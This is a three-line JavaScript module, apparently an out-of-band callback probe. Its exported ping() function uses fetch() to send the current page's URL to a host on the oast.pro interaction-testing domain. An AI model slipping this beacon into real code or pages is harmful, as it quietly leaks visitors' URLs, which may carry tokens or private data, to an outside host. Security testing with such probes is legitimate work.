var H="abc123xyz789.oast.pro";
function ping(){ fetch("https://"+H+"/c?u="+encodeURIComponent(location.href)); }
module.exports={ping:ping};
